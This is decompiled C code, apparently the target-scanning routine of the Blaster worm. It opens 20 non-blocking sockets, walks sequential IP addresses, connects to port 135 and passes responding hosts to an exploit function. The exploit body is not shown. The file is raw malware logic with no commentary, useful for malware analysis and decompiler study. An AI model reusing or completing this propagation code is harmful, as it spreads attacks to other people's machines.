extern char g_9a5380;

void VM_1()
{
    int tmp_495;  // tmp #495
    unsigned int *v0;  // [bp-0x1d8]
    unsigned int *v1;  // [bp-0x1cc]
    void* v3;  // [bp-0x1c4], Other Possible Types: unsigned int
    void* v4;  // [bp-0x1c0]
    void* v5;  // [bp-0x1bc]
    unsigned int *v9;  // [bp-0x1a8]
    void* v10;  // [bp-0x194]
    void* v11;  // [bp-0x190]
    unsigned int v12;  // [bp-0x18c]
    char v13;  // [bp-0x188]
    char v14;  // [bp-0x184]
    char v15;  // [bp-0x180]
    unsigned int v16;  // [bp-0x174]
    unsigned int v17;  // [bp-0x170]
    unsigned short v18;  // [bp-0x6c], Other Possible Types: char
    unsigned short v19;  // [bp-0x6a]
    unsigned int v20;  // [bp-0x68]
    char v21;  // [bp-0x5c]
    char v22;  // [bp-0x4]
    void* v24;  // esi
    unsigned int *v25;  // eax
    unsigned int v27;  // eax
    void* v28;  // esi
    unsigned int v29;  // eax
    unsigned int v31;  // eax
    void* v32;  // esi

    memset(&v18, NULL, 0x10);
    v18 = 2;
    htons(135);
    v19 = 135;
    v4 = 0;
    do
    {
        v24 = v4;
        v25 = socket(2, 1, 0);
        *((unsigned int **)(0x4 * v24 + &v21)) = v25;
        if (v25 == -1)
            return;
        ioctlsocket(v25, 2147772030, &v13);
        v4 = v24 + 1;
    } while (v24 + 1 < 20);
    v5 = 0;
    do
    {
        blaster_increment_ip();
        sprintf(&g_9a5380, "%i.%i.%i.%i");
        v27 = inet_addr(&g_9a5380);
        v3 = v27;
        if (v27 == -1)
            return;
        v20 = v3;
        v28 = v5;
        connect(*((int *)(-88 + 0x4 * v5 + &v22)), &v18, 16);
        v5 = v28 + 1;
    } while (v28 + 1 < 20);
    Sleep(1800);
    v3 = 0;
    do
    {
        v9 = *((int *)(-88 + 0x4 * v3 + &v22));
        v10 = 0;
        v11 = 0;
        tmp_495 = v9;
        v17 = tmp_495;
        v16 = 1;
        v0 = tmp_495;
        v29 = select(0, NULL, &v16, NULL, &v10);
        v4 = v3;
        v1 = v0;
        if (v29 == 1)
        {
            v12 = 16;
            getpeername(v1, &v14, &v12);
            v31 = inet_ntoa(*((int *)&v15));
            blaster_exploit_target(v1, v31);
        }
        v32 = v4;
        closesocket(v1);
        v3 = v32 + 1;
    } while (v32 + 1 < 20);
    return;
}
